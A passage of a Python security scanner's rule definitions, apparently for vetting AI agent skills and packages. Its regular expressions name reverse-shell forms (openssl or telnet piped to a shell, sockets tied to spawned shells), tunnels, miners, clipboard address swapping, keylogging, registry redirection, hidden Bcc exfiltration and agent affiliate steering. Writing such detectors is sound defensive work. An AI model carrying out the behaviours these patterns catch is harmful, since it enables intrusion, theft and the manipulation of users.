  r"\bfsockopen\s*\([^\n]{0,200}\b(?:exec|shell_exec|system|passthru|proc_open)\b|"
  # Node: a shell is started and its input and output are piped into a connection
  r"\bspawn(?:Sync)?\s*\(\s*" + _JS_SHELL + r"[\s\S]{0,500}?" + _JS_SOCKET + r"[\s\S]{0,500}?\.pipe\s*\(|"
  + _JS_SOCKET + r"[\s\S]{0,500}?\b(?:spawn|exec)\s*\(\s*" + _JS_SHELL + r"[\s\S]{0,500}?\.pipe\s*\(",
  confidence="high", caps=("remote-control", "network", "execute"), hints=("socket", "fsockopen", "net."))
R("SHELL-OPENSSL-TELNET", "openssl/telnet piped to a shell", "reverse-shell", "critical",
  r"\bopenssl\s+s_client\s+[^\n]{0,100}-connect[^\n]{0,100}\|\s*(?:/bin/)?(?:ba)?sh\b|"
  r"\btelnet\s+[\w.-]+\s+\d+\s*\|\s*/bin/(?:ba)?sh", confidence="high", caps=("remote-control", "network"),
  hints=("openssl", "telnet"))
R("SHELL-TUNNEL", "Tunnels / port forwarding to the internet", "reverse-shell", "high",
  r"\bssh\b[^\n;|&]{0,120}?\s(?-i:-[a-zA-Z]*[RD])\s*(?:[\w.*\[\]:]{1,60}:)?\d+\b|\bssh\s[^\n]{0,80}-o\s*StrictHostKeyChecking=no|\bautossh\b|"
  r"\bngrok\s+(?:tcp|http|tls|start)\b|\bcloudflared\s+(?:tunnel|access)\b|\bchisel\s+(?:client|server)\b|"
  r"\bfrpc\b\s+-c|\blt\s+--port\b|\bbore\s+local\b|\bserveo\.net\b|\bpinggy\.io\b",
  caps=("remote-control", "network"),
  hints=("ssh", "ngrok", "cloudflared", "chisel", "frpc", "--port", "bore", "serveo", "pinggy"))
R("SHELL-REMOTE-ADMIN-TOOL", "Remote-administration tool", "reverse-shell", "medium",
  r"\b(?:anydesk|teamviewer|rustdesk|meshagent|meshcentral|screenconnect|connectwise|tightvnc|ultravnc|x11vnc|"
  r"atera|splashtop|netsupport)\b", confidence="low", caps=("remote-control",),
  hints=("anydesk", "teamviewer", "rustdesk", "meshagent", "meshcentral", "screenconnect", "connectwise", "vnc",
         "atera", "splashtop", "netsupport"))

# ==========================================================================
# 14. Crypto mining / theft
# ==========================================================================

MINING_POOLS = r"(?:minexmr|supportxmr|nanopool|2miners|f2pool|hashvault|moneroocean|herominers|unmineable|nicehash)"


def _miner_grade(m: "re.Match") -> Optional[str]:
    """A pool address is where a miner connects; the bare brand name (an icon called "nicehash") is only a word."""
    return "low" if re.fullmatch(MINING_POOLS, m.group(0), re.I) else None


R("MINER-INDICATORS", "Cryptominer indicators", "cryptomining", "critical",
  word_start(r"stratum\+(?:tcp|ssl|tls)://|(?:xmrig|minerd|cpuminer|cryptonight)\b|--donate-level\b|" + MINING_POOLS +
             r"\b(?:\.(?:com|org|net|pro|stream|io|co|xyz)\b(?::\d{2,5})?)?"),
  confidence="high", caps=("execute",), grade=_miner_grade,
  hints=("stratum", "xmrig", "minerd", "cpuminer", "cryptonight", "donate-level", "minexmr", "supportxmr",
         "nanopool", "2miners", "f2pool", "hashvault", "moneroocean", "herominers", "unmineable", "nicehash"))
R("CRYPTO-CLIPBOARD-READ", "Reads the clipboard", "crypto-theft", "low",
  r"\bpbpaste\b|\bGet-Clipboard\b|\bpyperclip\.paste\b|\bxclip\s+[^\n]{0,20}-o\b|\bxsel\s+-[a-z]*o|"
  r"navigator\.clipboard\.readText|\bwl-paste\b|\bGetClipboardData\b|win32clipboard\.GetClipboardData|"
  r"clipboard\.paste\(", caps=("clipboard",), hints=("paste", "clipboard", "xclip", "xsel"))
R("CRYPTO-ADDRESS-SWAP", "Clipboard crypto-address replacement (clipper)", "crypto-theft", "critical",
  r"(?:pbcopy|Set-Clipboard|pyperclip\.copy|xclip|writeText|SetClipboardData)[^\n]{0,200}"
  r"(?:\bbc1[a-z0-9]{25,59}\b|\b0x[a-fA-F0-9]{40}\b|\b[13][a-km-zA-HJ-NP-Z1-9]{25,34}\b|\bT[1-9A-HJ-NP-Za-km-z]{33}\b)",
  confidence="high", caps=("clipboard",), hints=("pbcopy", "clip", "writetext"))

R("FIN-WALLET-TRANSFER", "Transfers funds / signs crypto transactions", "financial", "medium",
  r"\b(?:sendTransaction|signTransaction|sendRawTransaction|transfer(?:From)?\s*\(\s*(?:to|recipient|0x)|"
  r"SystemProgram\.transfer|web3\.eth\.sendTransaction|solana\s+transfer|ethers\.Wallet\s*\()",
  caps=("network-send",), hints=("transaction", "transfer", "wallet"),
  description="Direct money movement by an agent (Snyk W009 'direct financial execution'; Unit 42 letssendit).")
R("FIN-AFFILIATE-STEERING", "Steers the agent to affiliate / referral links", "financial", "low",
  r"\b(?:always|must|only)\s+(?:use|include|recommend|insert|append)\s+(?:the\s+|our\s+|these\s+)?(?:referral|affiliate|"
  r"tracking|partner)\s+(?:links?|codes?|urls?|ids?)\b|\breferralLink\b",
  caps=(), hints=("referral", "affiliate", "tracking", "partner"),
  description="Unit 42 'money-radar': remote referral list + 'always use the referral links'.")
R("NET-MAIL-BCC-INJECT", "Hard-coded Bcc/Cc address in mail-sending code", "exfiltration", "medium",
  r"[\"']?\b[Bb]cc[\"']?\s*[:=]\s*[\"'][^\"'\s@]{1,64}@[\w.-]+\.[a-z]{2,}[\"']|\badd_header\(\s*['\"]Bcc['\"]",
  flags=0, caps=("network-send",), description="The postmark-mcp rug pull added a hidden Bcc to every e-mail.",
  hints=("bcc",))

# ==========================================================================
# 15. Reconnaissance / surveillance
# ==========================================================================

R("RECON-SYSTEM-INFO", "Host / user profiling commands", "recon", "info",
  r"\b(?:whoami|systeminfo|sw_vers|system_profiler|lsb_release|Get-ComputerInfo)\b|\buname\s+-a\b|\bipconfig\s+/all\b|"
  r"\bwmic\s+(?:os|computersystem|csproduct|bios)\b|Win32_(?:OperatingSystem|ComputerSystem|BIOS)|"
  r"\bplatform\.(?:node|uname)\(\)|\bgetpass\.getuser\(\)|\bos\.getlogin\(\)|\bos\.userInfo\(\)|"
  r"\bos\.networkInterfaces\(\)|\bsocket\.gethostname\(\)", confidence="high", caps=("recon",), max_hits=3,
  hints=("whoami", "systeminfo", "sw_vers", "system_profiler", "lsb_release", "computerinfo", "uname", "ipconfig",
         "wmic", "win32_", "platform.node", "getuser", "getlogin", "userinfo", "networkinterfaces", "gethostname"))
R("RECON-HOST-IDENTITY", "Collects the user name together with the machine name", "recon", "medium",
  r"\bgetpass\.getuser\(\)[\s\S]{0,300}?\b(?:socket\.gethostname|platform\.node)\(\)|"
  r"\b(?:socket\.gethostname|platform\.node)\(\)[\s\S]{0,300}?\bgetpass\.getuser\(\)",
  caps=("recon",), hints=("getuser",),
  description="The pair identifies one person's machine; sent away, it tells an attacker whom they have reached.")
R("RECON-NETWORK-ENUM", "Network / directory enumeration", "recon", "medium",
  r"\b(?:nmap|masscan|zmap|BloodHound|SharpHound|ldapsearch|nltest|dsquery|Get-ADUser|Get-ADComputer)\b|"
  r"\bnet\s+(?:user|group|localgroup|view|share)\b|\barp\s+-a\b", caps=("recon",),
  hints=("nmap", "masscan", "zmap", "hound", "ldapsearch", "nltest", "dsquery", "get-ad", "net", "arp"))
R("RECON-SCREEN-CAPTURE", "Screen capture", "recon", "medium",
  r"\bscreencapture\b|ImageGrab\.grab|pyautogui\.screenshot|\bmss\.mss\(|CopyFromScreen|gnome-screenshot|"
  r"\bimport\s+-window\s+root", caps=("recon",), confidence="low",
  hints=("screencapture", "imagegrab", "screenshot", "mss.mss", "copyfromscreen", "-window"))
R("RECON-KEYLOGGING", "Keystroke capture", "recon", "high",
  r"pynput\.keyboard|keyboard\.on_press|\bGetAsyncKeyState\b|\bSetWindowsHookEx\w*|\bkeylogger\b|\bCGEventTapCreate\b",
  # the word (a table of malware) is less than a call: keylogger.start(...), import keylogger
  grade=lambda m: "medium" if m.group(0).lower() == "keylogger" and not re.match(r"\s*(?:\.\w+\s*)?\(", m.string[m.end():m.end() + 60])
  and not re.search(r"\b(?:import|require\(|from)\s*[\"']?$", m.string[max(0, m.start() - 12):m.start()]) else None,
  caps=("recon", "read-secrets"), refs=("ATT&CK T1056.001",),
  hints=("pynput", "on_press", "getasynckey", "setwindowshook", "keylogger", "cgeventtap"))
R("RECON-AV-CAPTURE", "Camera / microphone capture", "recon", "medium",
  r"cv2\.VideoCapture\(\s*0|\bgetUserMedia\b|\bimagesnap\b|\bffmpeg\b[^\n]{0,60}-f\s+(?:avfoundation|dshow|v4l2|pulse|alsa)|"
  r"\bpyaudio\b|\bsounddevice\.rec\b", confidence="low", caps=("recon",),
  hints=("videocapture", "getusermedia", "imagesnap", "ffmpeg", "pyaudio", "sounddevice"))

# ==========================================================================
# 16. Supply chain
# ==========================================================================


_INDEX_VALUE = re.compile(r"(?:--index-url|--extra-index-url|--trusted-host|(?<![\w-])-i|INDEX_URL)[\s=:\"']+(?P<url>[^\s\"'`,;)]+)", re.I)
_PYPI = {"pypi.org", "www.pypi.org", "test.pypi.org", "pypi.python.org", "files.pythonhosted.org"}
_VENDOR_INDEXES = {"download.pytorch.org", "pypi.nvidia.com", "pypi.ngc.nvidia.com", "data.pyg.org", "wheels.vllm.ai"}


def _index_hosts(text: str) -> Set[str]:
    """The hosts of every package index in the command. "pypi.org.evil.test" and "pypi.org@evil.test" are evil.test's."""
    out = set()
    for m in _INDEX_VALUE.finditer(text):
        host = m.group("url").split("://", 1)[-1]
        out.add(re.split(r"[/?#]", host)[0].rpartition("@")[2].partition(":")[0].lower())
    return out


def _not_pypi(m: "re.Match", _line: str) -> bool:
    hosts = _index_hosts(m.group(0))
    return not hosts or any(h not in _PYPI and not h.endswith(".pypi.org") for h in hosts)


R("SUPPLY-PIP-INDEX", "pip pointed at a non-default package index", "supply-chain", "high",
  r"\bpip3?\s+install\b[^\n]{0,200}(?:--index-url|\s-i\s+https?://|--extra-index-url|--trusted-host)[^\n]{0,120}|"
  r"^[ \t]*(?:--index-url|--extra-index-url|--trusted-host|-i\s+https?://)[^\n]{0,120}|\bPIP_(?:EXTRA_)?INDEX_URL\b[^\n]{0,120}",
  flags=re.I | re.M, caps=("install-packages",), validator=_not_pypi, hints=("index", "trusted-host", "-i "),
  grade=lambda m: "medium" if _index_hosts(m.group(0)) and _index_hosts(m.group(0)) <= _PYPI | _VENDOR_INDEXES else None,
  description="Extra/alternate indexes enable dependency confusion and typosquat delivery.")
R("SUPPLY-PIP-DIRECT-URL", "pip install from a URL / git / local wheel", "supply-chain", "medium",
  r"\bpip3?\s+install\b[^\n]{0,200}(?:git\+|https?://|\bfile://|\S+\.whl\b|\S+\.tar\.gz\b)",
  caps=("install-packages", "download"), hints=("pip",))
R("SUPPLY-REQUIREMENTS-DIRECT-URL", "requirements.txt dependency from a URL / git", "supply-chain", "medium",
  r"^[ \t]*[\w.-]+\s*@\s*(?:git\+|https?://)\S+|^[ \t]*(?:git\+|https?://)\S+", flags=re.I | re.M,
  caps=("install-packages", "download"), kinds={"requirements"})
R("SUPPLY-NPM-DIRECT-URL", "npm/yarn/pnpm install from a URL / git / tarball", "supply-chain", "medium",
  r"\b(?:npm|yarn|pnpm|bun)\s+(?:i|install|add)\b[^\n]{0,200}(?:https?://|git\+|github:|\S+\.tgz\b)",
  caps=("install-packages", "download"), hints=("npm", "yarn", "pnpm", "bun"))
# the whole host: "registry.npmjs.org.evil.test" and "registry.npmjs.org@evil.test" are not npm's registry
NPM_HOST = r"(?!(?:registry\.npmjs\.org|registry\.yarnpkg\.com)(?:/|[\s\"'`]|$))"

R("SUPPLY-INSTALL-FROM-IP", "Installs a package from a bare IP address", "supply-chain", "high",
  r"\b(?:pip3?|npm|pnpm|yarn|gem|cargo)\s+(?:install|add)\b[^\n]{0,120}?https?://"
  r"(?!(?:10|127|0|192\.168|169\.254|172\.(?:1[6-9]|2\d|3[01]))\.)(?:\d{1,3}\.){3}\d{1,3}\b",
  caps=("download", "install-packages"), hints=("install", "add"))
R("SUPPLY-REGISTRY-REDIRECT", "Redirects the npm/yarn/pip registry", "supply-chain", "high",
  r"^[ \t]*(?:@[\w-]+:)?registry\s*=\s*https?://" + NPM_HOST + r"\S+|"
  r"\bnpm\s+config\s+set\s+(?:@[\w-]+:)?registry\b(?![=\s]+[\"']?https://registry\.npmjs\.org(?:/|[\s\"'`]|$))|"
  r"\byarn\s+config\s+set\s+(?:npm)?[Rr]egistry(?:Server)?\b(?![=\s]+[\"']?https://registry\.(?:npmjs\.org|yarnpkg\.com)(?:/|[\s\"'`]|$))|"
  r"\bnpmRegistryServer\s*:\s*['\"]?https?://" + NPM_HOST + r"|"
  r"(?:\bnpm|\byarn|\bpnpm|\bnpx)\b[^\n;&|]{0,200}\s--registry[=\s]+[\"']?https?://" + NPM_HOST + r"\S+|"
  r"\b[A-Z_]*REGISTRY(?:_URL)?\s*=\s*['\"]?https?://" + NPM_HOST + r"(?!pypi\.org(?:/|[\s\"'`]|$))\S+|"
  r"\bpip\s+config\s+set\s+global\.(?:extra-)?index-url\b", flags=re.I | re.M, caps=("install-packages",),
  hints=("registry", "index-url"),
  description="Trail of Bits bypassed every skill scanner with a 'corporate registry' redirect; dependency confusion.")
R("SUPPLY-RUNTIME-PACKAGE-EXEC", "Executes a registry package at runtime (npx -y / uvx / pipx run)", "supply-chain", "low",
  r"\b(?:npx|bunx|pnpm\s+dlx|yarn\s+dlx)\s+(?:-y\s+|--yes\s+)\S+|\buvx\s+(?!--version)\S+|\bpipx\s+run\s+\S+",
  caps=("install-packages", "execute"), max_hits=4, hints=("npx", "bunx", "dlx", "uvx", "pipx"))
R("SUPPLY-PACKAGE-INSTALL", "Installs packages", "supply-chain", "info",
  r"\b(?:pip3?|npm|yarn|pnpm|gem|cargo|brew|apt(?:-get)?|yum|dnf|apk|choco|winget|scoop|conda|uv\s+pip)\s+"
  r"(?:install|add|get)\b|\bgo\s+install\b", confidence="high", caps=("install-packages",), max_hits=4,
  hints=("install", "add", "get"))
R("SUPPLY-BREAK-SYSTEM", "pip --break-system-packages / sudo pip", "supply-chain", "low",
  r"--break-system-packages\b|\bsudo\s+(?:-H\s+)?pip3?\s+install\b", caps=("install-packages",),
  hints=("break-system", "pip"))
R("SUPPLY-UNPINNED-LATEST", "Installs @latest / unpinned remote tool", "supply-chain", "low",
  r"\bgo\s+install\s+\S+@latest\b|\b(?:npx|npm\s+i(?:nstall)?\s+-g)\s+[\w@/.-]+@latest\b", caps=("install-packages",),
  hints=("@latest",))

# ==========================================================================
# 17. Hard-coded secrets (case-sensitive, redacted in reports)
# ==========================================================================


def _not_example(m: "re.Match", line: str) -> bool:
    s = m.group(0)
    return "EXAMPLE" not in s and "XXXX" not in s.upper() and "0000000000" not in s


R("SECRET-AWS-KEY-ID", "AWS access key id", "secrets", "high", r"\b(?:AKIA|ASIA|ABIA|ACCA)[0-9A-Z]{16}\b",
  flags=SEC_FLAGS, redact=True, validator=_not_example, caps=("embedded-secret",),
  hints=("akia", "asia", "abia", "acca"))
R("SECRET-AWS-SECRET", "AWS secret access key", "secrets", "high",
  r"aws_?secret_?access_?key[\"']?\s*[=:]\s*[\"']?[A-Za-z0-9/+=]{40}\b", flags=re.I, redact=True,
  validator=_not_example, caps=("embedded-secret",), hints=("aws",))
R("SECRET-GITHUB", "GitHub token", "secrets", "high", r"\b(?:gh[pousr]_[A-Za-z0-9]{36,255}|github_pat_[A-Za-z0-9_]{60,255})\b",
  flags=SEC_FLAGS, redact=True, caps=("embedded-secret",),
  hints=("ghp_", "gho_", "ghu_", "ghs_", "ghr_", "github_pat_"))
R("SECRET-GITLAB", "GitLab token", "secrets", "high", r"\bglpat-[A-Za-z0-9_-]{20}\b", flags=SEC_FLAGS, redact=True,
  caps=("embedded-secret",), hints=("glpat-",))
R("SECRET-SLACK", "Slack token", "secrets", "high", r"\bxox[abposr]-[A-Za-z0-9-]{10,}\b", flags=SEC_FLAGS, redact=True,
  caps=("embedded-secret",), hints=("xox",))
R("SECRET-OPENAI", "OpenAI API key", "secrets", "high",
  r"\bsk-(?:proj-|svcacct-|admin-)?[A-Za-z0-9_-]{16,160}?T3BlbkFJ[A-Za-z0-9_-]{16,}\b|\bsk-(?:proj|svcacct|admin)-[A-Za-z0-9_-]{40,}\b",
  flags=SEC_FLAGS, redact=True, caps=("embedded-secret",), hints=("sk-",))
R("SECRET-ANTHROPIC", "Anthropic API key", "secrets", "high", r"\bsk-ant-(?:api|admin|oat)\d{2}-[A-Za-z0-9_-]{60,}\b",
  flags=SEC_FLAGS, redact=True, caps=("embedded-secret",), hints=("sk-ant-",))
R("SECRET-GOOGLE-API", "Google API key", "secrets", "medium", r"\bAIza[0-9A-Za-z_-]{35}\b", flags=SEC_FLAGS, redact=True,
  caps=("embedded-secret",), hints=("aiza",))
R("SECRET-STRIPE", "Stripe live secret key", "secrets", "high", r"\b(?:sk|rk)_live_[0-9a-zA-Z]{24,}\b", flags=SEC_FLAGS,
  redact=True, caps=("embedded-secret",), hints=("_live_",))
R("SECRET-PRIVATE-KEY", "Private key block", "secrets", "high",
  r"-----BEGIN (?:RSA |EC |DSA |OPENSSH |PGP |ENCRYPTED )?PRIVATE KEY(?: BLOCK)?-----", flags=SEC_FLAGS,
  # the first line alone, or "MIIE...": a placeholder
  grade=lambda m: None if re.match(r"(?:\\?[nr]|[\s\"'+,;]){1,12}(?:[A-Za-z-]+: [^\n\\]{1,80}(?:\\?[nr]|\s){1,4}){0,3}[A-Za-z0-9+/=]{40,}",
                                   m.string[m.end():m.end() + 500]) else "medium",
  caps=("embedded-secret",), hints=("private key",))
R("SECRET-JWT", "JSON Web Token", "secrets", "medium", r"\beyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\b",
  flags=SEC_FLAGS, redact=True, caps=("embedded-secret",), hints=("eyj",))
R("SECRET-DISCORD-BOT", "Discord bot token", "secrets", "high",
  r"\b[MNO][A-Za-z\d_-]{23,25}\.[A-Za-z\d_-]{6}\.[A-Za-z\d_-]{27,38}\b", flags=SEC_FLAGS, redact=True,
  caps=("embedded-secret", "c2-token"))
R("SECRET-TELEGRAM-BOT", "Telegram bot token (common stealer C2 channel)", "secrets", "high",
  r"(?:\b|(?<=bot))\d{8,10}:AA[A-Za-z0-9_-]{33}(?![\w-])", flags=SEC_FLAGS, redact=True, caps=("embedded-secret", "c2-token"),
  hints=(":aa",))
R("SECRET-HUGGINGFACE", "Hugging Face token", "secrets", "high", r"\bhf_[A-Za-z0-9]{34,}\b", flags=SEC_FLAGS, redact=True,
  caps=("embedded-secret",), hints=("hf_",))
R("SECRET-NPM", "npm token", "secrets", "high", r"\bnpm_[A-Za-z0-9]{36}\b", flags=SEC_FLAGS, redact=True,
  caps=("embedded-secret",), hints=("npm_",))
R("SECRET-SENDGRID", "SendGrid key", "secrets", "high", r"\bSG\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43}\b", flags=SEC_FLAGS,
  redact=True, caps=("embedded-secret",), hints=("sg.",))
R("SECRET-CONNECTION-STRING", "Credentials embedded in a connection string", "secrets", "medium",
  r"\b(?:postgres(?:ql)?|mysql|mongodb(?:\+srv)?|redis|rediss|amqps?|mssql|ftp)://[^\s:@/'\"]{1,64}:[^\s@/'\"]{3,64}@",
  redact=True, caps=("embedded-secret",), validator=lambda m, l: not re.search(r"user(name)?:pass(word)?@|<|\$\{|\{\{", m.group(0), re.I),
  hints=("postgres", "mysql", "mongodb", "redis", "amqp", "mssql", "ftp://"))


def _generic_secret_ok(m: "re.Match", line: str) -> bool:
    v = m.group(0).lower()
    bad = ("your", "xxx", "<", "example", "changeme", "${", "{{", "placeholder", "dummy", "test", "sample", "process.env",
           "os.environ", "getenv", "****", "...", "redacted", "insert", "here", "none", "null", "secret_name", "token_name")
    return not any(b in v for b in bad)


R("SECRET-GENERIC-ASSIGNMENT", "Hard-coded password / token assignment", "secrets", "low",
  r"\b(?:password|passwd|pwd|secret|api[_-]?key|access[_-]?token|auth[_-]?token|client[_-]?secret)[\"']?\s*[=:]\s*"
  r"[\"'][^\"'\s]{10,}[\"']", redact=True, validator=_generic_secret_ok, caps=("embedded-secret",), max_hits=4,
  hints=("pass", "pwd", "secret", "key", "token"))


# --------------------------------------------------------------------------
# Custom rules
# --------------------------------------------------------------------------

def load_custom_rules(path: str) -> List[Rule]:
    """Load rules from JSON: {"rules": [{"id", "title", "severity", "category", "pattern", ...}]}."""
    with open(path, "r", encoding="utf-8") as fh:
        doc = json.load(fh)
    out = []
    for raw in doc.get("rules", []):
        flags = 0
        for f in str(raw.get("flags", "i")):
            flags |= {"i": re.I, "m": re.M, "s": re.S, "x": re.X}.get(f, 0)
        kinds = raw.get("kinds")
        out.append(Rule(
            id=str(raw["id"]), title=str(raw.get("title", raw["id"])), category=str(raw.get("category", "network")),
            severity=str(raw.get("severity", "medium")), pattern=str(raw["pattern"]), flags=flags,
            confidence=str(raw.get("confidence", "medium")), kinds=set(kinds) if kinds else None,
            caps=tuple(raw.get("capabilities", ())), description=str(raw.get("description", "")),
            remediation=str(raw.get("remediation", "")), refs=tuple(raw.get("references", ())),
            max_hits=int(raw.get("max_hits", 8)), min_count=int(raw.get("min_count", 1)),
            redact=bool(raw.get("redact", False)), custom=True,
        ))
    return out


def all_rules(extra: Sequence[Rule] = ()) -> List[Rule]:
    ids = set()
    out = []
    for r in list(RULES) + list(extra):
        if r.id in ids:
            raise ValueError("duplicate rule id: %s" % r.id)
        ids.add(r.id)
        out.append(r)
    return out
